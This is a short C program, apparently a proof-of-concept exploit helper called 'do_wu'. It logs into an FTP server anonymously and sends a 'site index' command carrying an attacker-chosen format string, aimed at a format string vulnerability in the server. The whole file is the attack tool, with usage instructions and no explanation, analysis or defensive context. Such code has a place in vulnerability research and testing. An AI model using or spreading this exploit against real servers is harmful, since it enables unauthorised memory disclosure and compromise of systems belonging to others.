#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netdb.h>
#include <unistd.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <errno.h>

int connect_to_server(char *host)
{
    struct hostent *hp;
    struct sockaddr_in cl;
    int sock;

    if (host == NULL || *host == '\0') {
        fprintf(stderr, "Invalid hostname\n");
        exit(1);
    }

    memset(&cl, 0, sizeof(cl));

    if ((cl.sin_addr.s_addr = inet_addr(host)) == INADDR_NONE) {
        if ((hp = gethostbyname(host)) == NULL) {
            fprintf(stderr, "Cannot resolve %s\n", host);
            exit(1);
        }

        memcpy(&cl.sin_addr, hp->h_addr_list[0], sizeof(cl.sin_addr));
    }

    if ((sock = socket(PF_INET, SOCK_STREAM, IPPROTO_TCP)) == -1) {
        fprintf(stderr, "Error creating socket: %s\n", strerror(errno));
        exit(1);
    }

    cl.sin_family = PF_INET;
    cl.sin_port = htons(2121);

    if (connect(sock, (struct sockaddr *)&cl, sizeof(cl)) == -1) {
        fprintf(stderr, "Cannot connect to %s: %s\n",
                host, strerror(errno));
        close(sock);
        return -1;
    }

    return sock;
}

int receive_from_server(int s, int print)
{
    int retval;
    char buff[1024 * 64];

    memset(buff, 0, sizeof(buff));
    retval = recv(s, buff, sizeof(buff) - 1, 0);

    if (retval > 0) {
        if (print)
            printf("%s", buff);
    } else {
        if (print)
            printf("Nothing to receive\n");

        return 0;
    }

    return 1;
}

int ftp_send(int s, char *psz)
{
    send(s, psz, strlen(psz), 0);
    return 1;
}

int syntax(void)
{
    printf("Use:\ndo_wu <host> <format string> [pause]\n");
    return 1;
}

int main(int argc, char *argv[])
{
    int s;
    char buff[1024 * 64];
    char tmp[4096];

    if (argc != 3 && argc != 4)
        return syntax();

    s = connect_to_server(argv[1]);

    if (s <= 0)
        return 1;

    receive_from_server(s, 0);

    ftp_send(s, "user anonymous\r\n");
    receive_from_server(s, 0);

    ftp_send(s, "pass foo@example.com\r\n");
    receive_from_server(s, 0);

    if (argc == 4 && atoi(argv[3]) == 1) {
        printf("Press a key to send the string...\n");
        getc(stdin);
    }

    memset(buff, 0, sizeof(buff));

    strcat(buff, "site index ");
    sprintf(tmp, "%.4000s\r\n", argv[2]);
    strcat(buff, tmp);

    ftp_send(s, buff);
    receive_from_server(s, 1);

    shutdown(s, SHUT_RDWR);
    close(s);

    return 0;
}